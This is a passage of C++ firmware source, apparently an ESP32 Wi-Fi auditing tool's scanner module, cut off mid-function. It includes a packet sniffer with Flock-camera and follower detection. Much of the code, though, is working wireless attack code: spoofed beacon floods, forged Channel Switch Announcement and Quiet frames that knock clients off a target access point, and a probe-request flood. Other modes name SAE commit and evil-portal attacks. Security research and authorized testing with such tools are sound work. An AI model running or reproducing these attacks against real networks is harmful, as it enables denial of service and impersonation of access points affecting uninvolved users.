    if (memcmp(mac, oui_list[i], 3) == 0) return true;
  }
  return false;
}

bool WiFiScan::isFlockProbeRequest(const uint8_t* frame, size_t len, const uint8_t mac[6]) {
  if (frame == nullptr || len < 26 || frame[0] != 0x40 ||
      (frame[1] & 0x0F) != 0 || !checkFlockWiFiOUI(mac))
    return false;

  static const uint8_t vendor_signature[] = {0x50, 0x6F, 0x9A, 0x16, 0x03, 0x01, 0x03};
  bool wildcard_ssid = false;
  bool vendor_match = false;
  for (size_t offset = 24; offset + 2 <= len;) {
    const uint8_t id = frame[offset];
    const uint8_t field_len = frame[offset + 1];
    offset += 2;
    if (field_len > len - offset) break;
    if (id == 0 && field_len == 0) wildcard_ssid = true;
    if (id == 0xDD && field_len >= sizeof(vendor_signature) &&
        memcmp(frame + offset, vendor_signature, sizeof(vendor_signature)) == 0)
      vendor_match = true;
    offset += field_len;
  }
  return wildcard_ssid && vendor_match;
}

String WiFiScan::checkEmptyProbe(String essid) {
  if (essid == "")
    return "<hidden>";
  else
    return essid;
}

void WiFiScan::beaconSnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  extern WiFiScan wifi_scan_obj;

  #ifdef HAS_GPS
    extern GpsInterface gps_obj;
    extern EvilPortal evil_portal_obj;
  #endif

  wifi_promiscuous_pkt_t *snifferPacket = (wifi_promiscuous_pkt_t*)buf;
  int len = snifferPacket->rx_ctrl.sig_len;

  uint8_t src_addr[] = {snifferPacket->payload[10],
                        snifferPacket->payload[11],
                        snifferPacket->payload[12],
                        snifferPacket->payload[13],
                        snifferPacket->payload[14],
                        snifferPacket->payload[15]};

  uint8_t dst_addr[] = {snifferPacket->payload[4],
                        snifferPacket->payload[5],
                        snifferPacket->payload[6],
                        snifferPacket->payload[7],
                        snifferPacket->payload[8],
                        snifferPacket->payload[9]};

  String display_string = "";
  String essid = "";

  char addr[] = "00:00:00:00:00:00";
  getMAC(addr, snifferPacket->payload, 10);

  if ((wifi_scan_obj.currentScanMode == WIFI_SCAN_PROBE) ||
      (wifi_scan_obj.currentScanMode == WIFI_SCAN_AP) ||
      (wifi_scan_obj.currentScanMode == WIFI_SCAN_PWN)) {
    if (type == WIFI_PKT_MGMT) {
      len -= 4;
      const wifi_ieee80211_packet_t *ipkt = (wifi_ieee80211_packet_t *)snifferPacket->payload;


      uint8_t target_mac[6] = {0xde, 0xad, 0xbe, 0xef, 0xde, 0xad};

      // It is a beacon
      if (snifferPacket->payload[0] == 0x80) {
        bool mac_match = true;
        for (int i = 0; i < 6; i++) {
          if (src_addr[i] != target_mac[i]) {
            mac_match = false;
            break;
          }
        }

        if (mac_match) {
          wifi_scan_obj.processPwnagotchiBeacon(snifferPacket->payload, len);
          return;
        }

        if (wifi_scan_obj.currentScanMode == WIFI_SCAN_PWN) {
          buffer_obj.append(snifferPacket, len);
          return;
        }
        else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_AP) {
          delay(random(0, 10));
          Serial.print(snifferPacket->rx_ctrl.rssi);
          Serial.print(F(" Ch: "));
          Serial.print((String)snifferPacket->rx_ctrl.channel + " ");
          //Serial.print(F(" BSSID: "));
          Serial.print(addr);
          //Serial.print(F(" ESSID Len: "));
          //Serial.print((String)snifferPacket->payload[37]);
          Serial.print(F(" ESSID: "));
          #ifdef HAS_FULL_SCREEN
            display_string.concat(snifferPacket->rx_ctrl.rssi);
            display_string.concat(" ");
            display_string.concat(snifferPacket->rx_ctrl.channel);
            display_string.concat(" ");
          #endif
          if (snifferPacket->payload[37] <= 0)
            display_string.concat(screenMac(addr));
          else {
            String display_essid;
            for (int i = 0; i < snifferPacket->payload[37]; i++)
            {
              Serial.print((char)snifferPacket->payload[i + 38]);
              display_essid.concat((char)snifferPacket->payload[i + 38]);
            }
            display_string.concat(screenName(display_essid));
          }

          int temp_len = display_string.length();

          #ifdef HAS_SCREEN
            for (int i = 0; i < 40 - temp_len; i++)
            {
              display_string.concat(" ");
            }
      
            Serial.print(F(" "));
      
            if (!display_obj.printing) {
              display_obj.loading = true;
              display_obj.queueLine(display_string);
              display_obj.loading = false;
            }
          #endif

          Serial.println();

          buffer_obj.append(snifferPacket, len);
        }    
      }
      else if (snifferPacket->payload[0] == 0x40) {
        if (wifi_scan_obj.currentScanMode == WIFI_SCAN_PROBE) {
          String probe_req_essid;

          delay(random(0, 10));
          Serial.print(snifferPacket->rx_ctrl.rssi);
          Serial.print(F(" Ch: "));
          Serial.print(snifferPacket->rx_ctrl.channel);
          Serial.print(F(" Client: "));
          Serial.print(addr);
          display_string.concat(screenMac(addr));
          Serial.print(F(" Requesting: "));
          display_string.concat(" -> ");
          for (int i = 0; i < snifferPacket->payload[25]; i++)
          {
            Serial.print((char)snifferPacket->payload[26 + i]);
            probe_req_essid.concat((char)snifferPacket->payload[26 + i]);
          }

          probe_req_essid = wifi_scan_obj.checkEmptyProbe(probe_req_essid);

          display_string.concat(screenName(probe_req_essid));

          if (probe_req_essid.length() > 0) {
              bool essidExist = false;
              for (int i = 0; i < probe_req_ssids->size(); i++) {
                  ProbeReqSsid cur_probe_ssid = probe_req_ssids->get(i);
                  if (cur_probe_ssid.essid == probe_req_essid) {
                      cur_probe_ssid.requests++;
                probe_req_ssids->set(i, cur_probe_ssid);
                      essidExist = true;
                      break;
                  }
              }
              if (!essidExist) {
                ProbeReqSsid probeReqSsid;
                probeReqSsid.essid = probe_req_essid;
                probeReqSsid.requests = 1;
                probeReqSsid.selected = false;
                marauder::memoryGuardedAdd(probe_req_ssids, probeReqSsid);
              }
          }
          // Print spaces because of the rotating lines of the hardware scroll.
          // The same characters print from previous lines so I just overwrite them
          // with spaces.
          #ifdef HAS_SCREEN
            for (int i = 0; i < 19 - snifferPacket->payload[25]; i++)
            {
              display_string.concat(" ");
            }
      
            display_obj.queueLine(display_string);
          #endif
          
          Serial.println();    

          buffer_obj.append(snifferPacket, len);
        }
      }
    }
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_RAW_CAPTURE) {
    if (type == WIFI_PKT_MGMT)
    {
      len -= 4;
      wifi_scan_obj.mgmt_frames++;

      // Do our counts
      if (snifferPacket->payload[0] == 0x40) // Probe request
        wifi_scan_obj.req_frames++;
      else if (snifferPacket->payload[0] == 0x50) // Probe response
        wifi_scan_obj.resp_frames++;
      else if (snifferPacket->payload[0] == 0x80) // Beacon
        wifi_scan_obj.beacon_frames++;
      else if (snifferPacket->payload[0] == 0xC0) // Deauth
        wifi_scan_obj.deauth_frames++;
      else if (((snifferPacket->payload[30] == 0x88 && snifferPacket->payload[31] == 0x8e) || ( snifferPacket->payload[32] == 0x88 && snifferPacket->payload[33] == 0x8e))) // eapol
        wifi_scan_obj.eapol_frames++;

      // Get min/max rssi
      if (snifferPacket->rx_ctrl.rssi < wifi_scan_obj.min_rssi)
        wifi_scan_obj.min_rssi = snifferPacket->rx_ctrl.rssi;
      
      if (snifferPacket->rx_ctrl.rssi > wifi_scan_obj.max_rssi)
        wifi_scan_obj.max_rssi = snifferPacket->rx_ctrl.rssi;
    }
    else {
      wifi_scan_obj.data_frames++;
    }
    buffer_obj.append(snifferPacket, len);
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_SIG_STREN) {
    if (!wifi_scan_obj.fox_hunt_target.active || len < 22)
      return;

    // A target can be the transmitter, receiver, or BSSID depending on frame direction.
    const uint8_t address_offsets[] = {4, 10, 16};
    bool found = false;
    for (uint8_t offset : address_offsets) {
      if (wifi_scan_obj.updateFoxHuntRssi(&snifferPacket->payload[offset], snifferPacket->rx_ctrl.rssi, snifferPacket->rx_ctrl.channel)) {
        found = true;
        break;
      }
    }
    if (!found)
      return;

    Serial.println(wifi_scan_obj.fox_hunt_target.name + " RSSI: " + String(wifi_scan_obj.fox_hunt_target.rssi));
    buffer_obj.append(snifferPacket, len);
  }
  else if (wifi_scan_obj.currentScanMode == BT_SCAN_FLOCK) {
    if (type == WIFI_PKT_MGMT && len > 4) {
      len -= 4;
      if (wifi_scan_obj.isFlockProbeRequest(snifferPacket->payload, len, src_addr)) {
          String probe_req_essid = wifi_scan_obj.checkEmptyProbe("");
          #ifdef HAS_SCREEN
            display_string.concat(MAGENTA_KEY);
            display_string.concat((String)snifferPacket->rx_ctrl.rssi);
            display_string.concat(" ");
            display_string.concat(screenMac(addr));
            display_string.concat(" -> ");
            display_string.concat(screenName(probe_req_essid));

            int temp_len = display_string.length();

            for (int i = 0; i < 40; i++)
            {
              display_string.concat(" ");
            }

            if (!display_obj.printing) {
              display_obj.loading = true;
              display_obj.queueLine(display_string);
              display_obj.loading = false;
            }
          #endif

          Serial.println(display_string);

          buffer_obj.append(snifferPacket, len);
          return;
      }
    }
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_WAR_DRIVE) {
    if (type == WIFI_PKT_MGMT && len > 4) {
      len -= 4;
      if (wifi_scan_obj.isFlockProbeRequest(snifferPacket->payload, len, src_addr)) {
        if (!wifi_scan_obj.seen_mac(src_addr)) {
          wifi_scan_obj.save_mac(src_addr);
          #ifdef HAS_GPS
            wifi_scan_obj.flock_devices++;
            String wardrive_line =
              macToString(src_addr) + "," +
              "Flock," +
              wifi_scan_obj.security_int_to_string(WIFI_AUTH_WPA2_PSK) + "," +
              gps_obj.getDatetime() + "," +
              (String)wifi_scan_obj.set_channel + "," +
              (String)wigleFrequencyMHz(wifi_scan_obj.set_channel) + "," +
              (String)snifferPacket->rx_ctrl.rssi + "," +
              gps_obj.getLat() + "," +
              gps_obj.getLon() + "," +
              gps_obj.getAlt() + "," +
              gps_obj.getAccuracy() + ",,0,WIFI\n";

            Serial.print((String)wifi_scan_obj.mac_history_cursor + " | " + wardrive_line);

            if (gps_obj.getFixStatus() && !wifi_scan_obj.isGeofencePaused()) {
              buffer_obj.append(wardrive_line);
            }
          #endif
        }
      }
    }
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_DETECT_FOLLOW) {
    int frame_check = wifi_scan_obj.update_mac_entry(src_addr, snifferPacket->rx_ctrl.rssi);

    if (frame_check >= mac_history_len_half) {
      int32_t dloc = 0;
      bool is_following = is_following_candidate_light(wifi_scan_obj.mac_entries[frame_check - mac_history_len_half], millis(), &dloc);
      if (is_following) {
        wifi_scan_obj.mac_entries[frame_check - mac_history_len_half].dloc = dloc;
        wifi_scan_obj.mac_entries[frame_check - mac_history_len_half].following = is_following;
        buffer_obj.append(snifferPacket, len);
      }
    }
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_ATTACK_DOPPELGANGER) {
    // Competing-SAE audit: classify every frame (management AND data) into
    // per-victim verdict events. No pcap/display stream for this attack.
    wifi_scan_obj.doppelRx(snifferPacket->payload, len, src_addr, dst_addr, type);
  }
  else if ((wifi_scan_obj.currentScanMode == WIFI_SCAN_SAE_COMMIT) ||
           (wifi_scan_obj.currentScanMode == WIFI_ATTACK_SAE_COMMIT) ||
           (wifi_scan_obj.currentScanMode == WIFI_ATTACK_COOKIE_GUZZLER)) {
    if (type == WIFI_PKT_MGMT) {
      uint16_t group = 0;
      size_t act_len = 0;
      size_t act_off = 0;

      String src_addr_str = macToString(src_addr);
      String dst_addr_str = macToString(dst_addr);

      if (wifi_scan_obj.getSAEACT(snifferPacket->payload, len, group, act_len)) {
        wifi_scan_obj.mgmt_frames++;
        if (wifi_scan_obj.currentScanMode == WIFI_ATTACK_COOKIE_GUZZLER) {
          // Attribute every SAE frame transmitted BY a targeted AP
          // (addr2 == bssid for AP-originated frames) to that AP's audit
          // counter. Frames from real stations (addr2 = client MAC) do not
          // match and are correctly ignored.
          extern LinkedList<AccessPoint>* access_points;
          for (int i = 0; i < access_points->size(); i++) {
            AccessPoint ap = access_points->get(i);
            if (ap.selected && wifi_scan_obj.mac_cmp(src_addr, ap.bssid)) {
              ap.guz_rx++;
              access_points->set(i, ap);
              break;
            }
          }
        }
        if ((wifi_scan_obj.currentScanMode != WIFI_ATTACK_SAE_COMMIT) &&
            (wifi_scan_obj.currentScanMode != WIFI_ATTACK_COOKIE_GUZZLER)) {
          #ifdef HAS_SCREEN
            display_string.concat(WHITE_KEY);
            display_string.concat((String)snifferPacket->rx_ctrl.rssi);
            display_string.concat(" ");
            display_string.concat(screenMac(src_addr_str));
            display_string.concat(" -> ");
            display_string.concat(screenMac(dst_addr_str));

            int temp_len = display_string.length();

            for (int i = 0; i < 40; i++)
            {
              display_string.concat(" ");
            }

            //while (display_obj.printing)
            //  delay(1);
            if (!display_obj.printing) {
              display_obj.loading = true;
              display_obj.queueLine(display_string);
              display_obj.loading = false;
            }
          #endif

          Serial.print(src_addr_str + " -> " + dst_addr_str);
          if (act_len > 0) {
            Serial.print(F(" ACT: "));
            Serial.print(hexDump(current_act, act_len));
          }

          Serial.print(F(" Frame Len: "));
          Serial.println(len);

          buffer_obj.append(snifferPacket, len);
        }
      }
    }
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_DEAUTH) {
    if (type == WIFI_PKT_MGMT) {
      if ((snifferPacket->payload[0] == 0xA0 || snifferPacket->payload[0] == 0xC0 )) {
        Serial.print(snifferPacket->rx_ctrl.rssi);
        Serial.print(F(" Ch: "));
        Serial.print((String)snifferPacket->rx_ctrl.channel + " ");
        Serial.print(macToString(src_addr));
        Serial.print(F(" -> "));
        Serial.print(macToString(dst_addr));

        #ifdef HAS_SCREEN
          display_string.concat(snifferPacket->rx_ctrl.rssi);

          display_string.concat(" ");
          display_string.concat((String)snifferPacket->rx_ctrl.channel);
          display_string.concat(" ");
          display_string.concat(screenMac(macToString(src_addr)));
          display_string.concat(" > ");
          display_string.concat(screenMac(macToString(dst_addr)));

          for (int i = 0; i < 19 - snifferPacket->payload[37]; i++)
          {
            display_string.concat(" ");
          }
    
          Serial.print(F(" "));
    
          display_obj.queueLine(display_string);
        #endif
        
        Serial.println();

        buffer_obj.append(snifferPacket, len);
      }
    }
  }
}

void WiFiScan::broadcastCustomBeacon(uint32_t current_time, AccessPoint custom_ssid, int scan_mode) {
  if (scan_mode == WIFI_ATTACK_AP_SPAM) {
    char essid[33] = {};
    custom_ssid.essid.toCharArray(essid, sizeof(essid));
    uint8_t spoof_bssid[6];
    memcpy(spoof_bssid, custom_ssid.bssid, sizeof(spoof_bssid));
    marauder::makeLocalUnicastBssid(spoof_bssid);
    marauder::BeaconIdentity identity;
    populateBeaconIdentity(
      identity,
      essid,
      custom_ssid.channel,
      spoof_bssid
    );
    identity.sequence = compatibility_beacon_sequence;
    transmitBeaconIdentity(identity, current_time);
    compatibility_beacon_sequence = identity.sequence;
    return;
  }

  uint8_t target_channel = custom_ssid.channel;

  // Get post-essid stuff ready
  const uint8_t* post = nullptr;
  int post_len = 0;



  static const uint8_t post_csa[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
    0x03, 0x01, 0x00,
    0x25, 0x03, 0x01, 0x00, 0xff
  };

  static const uint8_t post_quiet[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
    0x03, 0x01, 0x00, 0x07, 0x06, 0x55, 0x53, 0x20,
    0x64, 0x0b, 0x14, 0x20, 0x01, 0x00, 0x05, 0x04, 0x00, 0x01,
    0x00, 0x00, 0x32, 0x04, 0x0c, 0x12, 0x18, 0x60, 0x28, 0x06,
    0x01, 0x05, 0xff, 0xff, 0x00, 0x64
  };

  // Determine channels based on attack
  #ifndef HAS_DUAL_BAND
    set_channel = random(1,15); 
  #else
    set_channel = dual_band_channels[random(0, DUAL_BAND_CHANNELS)];
  #endif
  if (scan_mode == WIFI_ATTACK_CSA) {
    set_channel = custom_ssid.channel;
    while (target_channel == custom_ssid.channel) {
      #ifndef HAS_DUAL_BAND
        target_channel = random(1,15);
      #else
        target_channel = dual_band_channels[random(0, DUAL_BAND_CHANNELS)];
      #endif
    }
  } else if (scan_mode == WIFI_ATTACK_QUIET) {
    set_channel = custom_ssid.channel;
  } else if (scan_mode == WIFI_ATTACK_AP_SPAM) {
    set_channel = custom_ssid.channel;
  }

  this->changeChannel(this->set_channel);
  delay(1);

  // Figure out what's going at the end and the lengths
  uint8_t temp[64]; // big enough for worst case
  if (scan_mode == WIFI_ATTACK_CSA) {
    memcpy(temp, post_csa, sizeof(post_csa));
    temp[12] = custom_ssid.channel;
    temp[16] = target_channel;
    post = temp;
    post_len = sizeof(post_csa);
  } else if (scan_mode == WIFI_ATTACK_QUIET) {
    memcpy(temp, post_quiet, sizeof(post_quiet));
    temp[12] = custom_ssid.channel;
    post = temp;
    post_len = sizeof(post_quiet);
  } else {
    post = post_base;
    post_len = sizeof(post_base);
  }

  // Figure out ESSID stuff and lengths based on attack type
  char ESSID[custom_ssid.essid.length() + 1] = {};
  custom_ssid.essid.toCharArray(ESSID, custom_ssid.essid.length() + 1);

  int realLen = strlen(ESSID);
  int ssidLen = realLen;
  if ((scan_mode != WIFI_ATTACK_CSA) &&
      (scan_mode != WIFI_ATTACK_QUIET))
    ssidLen = random(realLen, 33);

  int numSpace = ssidLen - realLen;
  int fullLen = ssidLen;

  int frame_len = 37 + post_len + fullLen + 1;

  uint8_t temp_frame[frame_len];
  memcpy(temp_frame, packet, frame_len);

  // Set source address based on attack
  if ((scan_mode != WIFI_ATTACK_CSA) &&
      (scan_mode != WIFI_ATTACK_QUIET)) {
    temp_frame[10] = temp_frame[16] = (random(256) & 0xFE) | 0x02;
    temp_frame[11] = temp_frame[17] = random(256);
    temp_frame[12] = temp_frame[18] = random(256);
    temp_frame[13] = temp_frame[19] = random(256);
    temp_frame[14] = temp_frame[20] = random(256);
    temp_frame[15] = temp_frame[21] = random(256);
  } else {
    temp_frame[10] = temp_frame[16] = custom_ssid.bssid[0];
    temp_frame[11] = temp_frame[17] = custom_ssid.bssid[1];
    temp_frame[12] = temp_frame[18] = custom_ssid.bssid[2];
    temp_frame[13] = temp_frame[19] = custom_ssid.bssid[3];
    temp_frame[14] = temp_frame[20] = custom_ssid.bssid[4];
    temp_frame[15] = temp_frame[21] = custom_ssid.bssid[5];
  }

  temp_frame[37] = fullLen;

  for(int i = 0; i < realLen; i++)
    temp_frame[38 + i] = ESSID[i];

  if ((scan_mode != WIFI_ATTACK_CSA) &&
      (scan_mode != WIFI_ATTACK_QUIET)) {
    for(int i = 0; i < numSpace; i++)
      temp_frame[38 + realLen + i] = 0x20;

  }

  memcpy(temp_frame + (38 + fullLen), post, post_len);

  if ((scan_mode != WIFI_ATTACK_CSA) &&
      (scan_mode != WIFI_ATTACK_QUIET))
    setBeaconFrameChannel(temp_frame, sizeof(temp_frame), fullLen, set_channel); // GCOVR_EXCL_LINE

  temp_frame[34] = custom_ssid.beacon[0];
  temp_frame[35] = custom_ssid.beacon[1];
  
  for (int i = 0; i < 2; i++)
    esp_wifi_80211_tx(WIFI_IF_AP, temp_frame, sizeof(temp_frame), false);

  packets_sent = packets_sent + 2;
}

void WiFiScan::broadcastCustomBeacon(uint32_t current_time, ssid custom_ssid, bool for_camera) {
  if (!for_camera) {
    char essid[33] = {};
    custom_ssid.essid.toCharArray(essid, sizeof(essid));
    uint8_t bssid[6];
    memcpy(bssid, custom_ssid.bssid, sizeof(bssid));
    marauder::makeLocalUnicastBssid(bssid);
    marauder::BeaconIdentity identity;
    populateBeaconIdentity(identity, essid, custom_ssid.channel, bssid);
    identity.sequence = compatibility_beacon_sequence;
    transmitBeaconIdentity(identity, current_time);
    compatibility_beacon_sequence = identity.sequence;
    return;
  }

  set_channel = custom_ssid.channel;

  const uint8_t* post = nullptr;



  static const uint8_t post_base_for_camera[] = {
    0x01, 0x08, 0x8b, 0x96, 0x82, 0x84, 0x0c, 0x18, 0x30, 0x60,
    0x03, 0x01, 0x01, 0x05, 0x06, 0x00, 0x01, 0x00, 0x00, 0x00,
    0x00, 0x2a, 0x01, 0x00, 0x32, 0x04, 0x6c, 0x12, 0x24, 0x48,
    0x30, 0x1a, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x02,
    0x80, 0x00, 0x00, 0x00, 0x00, 0x0f, 0xac, 0x06, 0x2d, 0x1a,
    0x6e, 0x11, 0x00, 0xff, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x3d, 0x16, 0x01, 0x05,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x7f, 0x0c, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0xdd, 0x18, 0x00, 0x50, 0xf2, 0x02,
    0x01, 0x01, 0x04, 0x00, 0x03, 0xa4, 0x00, 0x00, 0x27, 0xa4,
    0x00, 0x00, 0x42, 0x43, 0x5e, 0x00, 0x62, 0x32, 0x2f, 0x00
  };

  int post_len = sizeof(post_base);

  if (for_camera)
    post_len = sizeof(post_base_for_camera);

  char ESSID[custom_ssid.essid.length() + 1] = {};
  custom_ssid.essid.toCharArray(ESSID, custom_ssid.essid.length() + 1);

  int ssidLen = strlen(ESSID);
  int fullLen = ssidLen;

  int frame_len = 37 + post_len + fullLen + 1;

  uint8_t temp_frame[frame_len];
  memcpy(temp_frame, packet, frame_len);

  this->changeChannel(this->set_channel);
  delay(1);  

  // Randomize SRC MAC
  temp_frame[10] = temp_frame[16] = custom_ssid.bssid[0];
  temp_frame[11] = temp_frame[17] = custom_ssid.bssid[1];
  temp_frame[12] = temp_frame[18] = custom_ssid.bssid[2];
  temp_frame[13] = temp_frame[19] = custom_ssid.bssid[3];
  temp_frame[14] = temp_frame[20] = custom_ssid.bssid[4];
  temp_frame[15] = temp_frame[21] = custom_ssid.bssid[5];

  temp_frame[37] = fullLen;

  for(int i = 0; i < ssidLen; i++)
    temp_frame[38 + i] = ESSID[i];

  
  if (!for_camera)
    memcpy(temp_frame + (38 + fullLen), post_base, post_len);
  else
    memcpy(temp_frame + (38 + fullLen), post_base_for_camera, post_len);

  setBeaconFrameChannel(temp_frame, sizeof(temp_frame), fullLen, set_channel); // GCOVR_EXCL_LINE
  
  for (int i = 0; i < 2; i++) {
    uint16_t seq = (packets_sent & 0x0FFF) << 4;  // 12-bit sequence number
    temp_frame[22] = seq & 0xFF;        // low byte
    temp_frame[23] = (seq >> 8) & 0xFF;
    esp_wifi_80211_tx(WIFI_IF_AP, temp_frame, sizeof(temp_frame), false);
    packets_sent++;
  }

}

uint8_t WiFiScan::randomVisibleBeaconChannel() {
  #ifdef HAS_DUAL_BAND
    static const uint8_t channels_dual_band[] = {
      1, 6, 11,
      36, 40, 44, 48
    };
    return channels_dual_band[random(
      sizeof(channels_dual_band) / sizeof(channels_dual_band[0])
    )];
  #else
    static const uint8_t channels_24ghz[] = {1, 6, 11};
    return channels_24ghz[random(
      sizeof(channels_24ghz) / sizeof(channels_24ghz[0])
    )];
  #endif
}

void WiFiScan::generateBeaconBssid(
  uint8_t bssid[6],
  const marauder::BeaconIdentity* existing,
  size_t existing_count
) {
  bool duplicate = false;
  do {
    for (size_t i = 0; i < 6; ++i)
      bssid[i] = random(256);
    marauder::makeLocalUnicastBssid(bssid);

    duplicate = false;
    for (size_t i = 0; i < existing_count; ++i) {
      if (memcmp(bssid, existing[i].bssid, 6) == 0) {
        duplicate = true;
        break;
      }
    }
  } while (duplicate);
}

void WiFiScan::populateBeaconIdentity(
  marauder::BeaconIdentity& identity,
  const char* essid,
  uint8_t channel,
  const uint8_t* bssid
) {
  memset(&identity, 0, sizeof(identity));
  identity.ssid_length = strnlen(essid, marauder::kMaxBeaconSsidLength);
  memcpy(identity.ssid, essid, identity.ssid_length);
  identity.ssid[identity.ssid_length] = '\0';
  identity.channel = channel;
  identity.sequence = random(0x1000);
  if (bssid != nullptr)
    memcpy(identity.bssid, bssid, sizeof(identity.bssid));
  else
    generateBeaconBssid(identity.bssid, nullptr, 0);
}

void WiFiScan::generateRandomBeaconCycle(uint32_t current_time) {
  for (size_t i = 0; i < marauder::kRandomBeaconIdentityCount; ++i) {
    char essid[17] = {};
    bool duplicate = false;
    do {
      const uint8_t length = random(8, sizeof(essid));
      for (uint8_t j = 0; j < length; ++j)
        essid[j] = alfa[random(65)];
      essid[length] = '\0';

      duplicate = false;
      for (size_t j = 0; j < i; ++j) {
        if (strcmp(essid, random_beacon_identities[j].ssid) == 0) {
          duplicate = true;
          break;
        }
      }
    } while (duplicate);

    populateBeaconIdentity(
      random_beacon_identities[i],
      essid,
      randomVisibleBeaconChannel()
    );
    generateBeaconBssid(
      random_beacon_identities[i].bssid,
      random_beacon_identities,
      i
    );
  }

  std::sort(
    random_beacon_identities,
    random_beacon_identities + marauder::kRandomBeaconIdentityCount,
    [](const marauder::BeaconIdentity& left, const marauder::BeaconIdentity& right) {
      return left.channel < right.channel;
    }
  );
  random_beacon_cycle_started = current_time;
  random_beacon_cycle_ready = true;
}

void WiFiScan::generateNamedBeaconSet(
  marauder::BeaconIdentity* identities,
  size_t identity_count,
  const char* const* names
) {
  const uint8_t channel = randomVisibleBeaconChannel();
  for (size_t i = 0; i < identity_count; ++i) {
    populateBeaconIdentity(identities[i], names[i], channel);
    generateBeaconBssid(identities[i].bssid, identities, i);
  }

  std::sort(
    identities,
    identities + identity_count,
    [](const marauder::BeaconIdentity& left, const marauder::BeaconIdentity& right) {
      return left.channel < right.channel;
    }
  );
}

bool WiFiScan::setBeaconTransmitChannel(uint8_t channel) {
  if (beacon_transmit_channel == channel)
    return true;

  const esp_err_t result = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  if (result != ESP_OK) {
    static uint32_t next_channel_error_log = 0;
    const uint32_t now = millis();
    if (static_cast<int32_t>(now - next_channel_error_log) >= 0) {
      Serial.printf("Beacon channel %u failed: %s (%d)\n", channel, esp_err_to_name(result), result);
      next_channel_error_log = now + 1000;
    }
    return false;
  }

  set_channel = channel;
  beacon_transmit_channel = channel;
  delay(1);
  return true;
}

void WiFiScan::transmitBeaconIdentity(
  marauder::BeaconIdentity& identity,
  uint32_t current_time,
  uint8_t copies
) {
  if (!setBeaconTransmitChannel(identity.channel))
    return;

  for (uint8_t i = 0; i < copies; ++i) {
    uint8_t frame[marauder::kMaxOpenBeaconFrameLength];
    const size_t frame_length = marauder::buildOpenBeaconFrame(
      frame,
      sizeof(frame),
      identity,
      static_cast<uint64_t>(current_time) * 1000ULL
    );
    if (frame_length == 0)
      return;

    esp_err_t result = ESP_ERR_NO_MEM;
    constexpr uint8_t max_attempts = 3;
    constexpr uint8_t pacing_ms = 4;
    for (uint8_t attempt = 0; attempt < max_attempts; ++attempt) {
      result = esp_wifi_80211_tx(
        WIFI_IF_AP,
        frame,
        frame_length,
        false
      );
      delay(pacing_ms);
      if (result != ESP_ERR_NO_MEM)
        break;
    }

    if (result == ESP_OK) {
      ++packets_sent;
      identity.sequence = (identity.sequence + 1) & 0x0fff;
    } else {
      static uint32_t next_tx_error_log = 0;
      const uint32_t now = millis();
      if (static_cast<int32_t>(now - next_tx_error_log) >= 0) {
        Serial.printf(
          "Beacon TX failed ch=%u len=%u: %s (%d)\n",
          identity.channel,
          static_cast<unsigned>(frame_length),
          esp_err_to_name(result),
          result
        );
        next_tx_error_log = now + 1000;
      }
    }
  }
}

void WiFiScan::transmitBeaconSet(
  marauder::BeaconIdentity* identities,
  size_t identity_count,
  uint32_t current_time
) {
  for (size_t i = 0; i < identity_count; ++i)
    transmitBeaconIdentity(identities[i], current_time);
}

void WiFiScan::broadcastSetSSID(
  uint32_t current_time,
  const char* ESSID,
  uint8_t chan,
  bool legit
) {
  const uint8_t channel = chan == 0 ? randomVisibleBeaconChannel() : chan;
  uint8_t bssid[6];
  if (legit)
    esp_read_mac(bssid, ESP_MAC_WIFI_SOFTAP);
  else
    generateBeaconBssid(bssid, nullptr, 0);

  marauder::BeaconIdentity identity;
  populateBeaconIdentity(identity, ESSID, channel, bssid);
  identity.sequence = compatibility_beacon_sequence;
  transmitBeaconIdentity(identity, current_time, 3);
  compatibility_beacon_sequence = identity.sequence;
}

void WiFiScan::broadcastRandomSSID(uint32_t current_time) {
  if (!random_beacon_cycle_ready ||
      marauder::beaconCycleExpired(
        current_time,
        random_beacon_cycle_started,
        marauder::kRandomBeaconCycleMs
      ))
    generateRandomBeaconCycle(current_time);

  transmitBeaconSet(
    random_beacon_identities,
    marauder::kRandomBeaconIdentityCount,
    current_time
  );
}

// Function to send probe flood to all "active" access points
void WiFiScan::sendProbeAttack(uint32_t currentTime) {
  // Itterate through all access points in list
  for (int i = 0; i < access_points->size(); i++) {

    AccessPoint access_point = access_points->get(i);

    // Check if active
    if (access_point.selected) {
      this->set_channel = access_point.channel;
      this->changeChannel(this->set_channel);
      delay(1);
      
      // Build packet
      // Randomize SRC MAC
      
      prob_req_packet[10] = random(256);
      prob_req_packet[11] = random(256);
      prob_req_packet[12] = random(256);
      prob_req_packet[13] = random(256);
      prob_req_packet[14] = random(256);
      prob_req_packet[15] = random(256);

      // Set SSID length
      int ssidLen = access_point.essid.length();
      int fullLen = ssidLen;
      prob_req_packet[25] = fullLen;

      // Insert ESSID
      char buf[access_point.essid.length() + 1] = {};
      access_point.essid.toCharArray(buf, access_point.essid.length() + 1);
      
      for(int i = 0; i < ssidLen; i++)
        prob_req_packet[26 + i] = buf[i];

      uint8_t postSSID[40] = {0x00, 0x00, 0x01, 0x08, 0x8c, 0x12, 
                              0x18, 0x24, 0x30, 0x48, 0x60, 0x6c, 
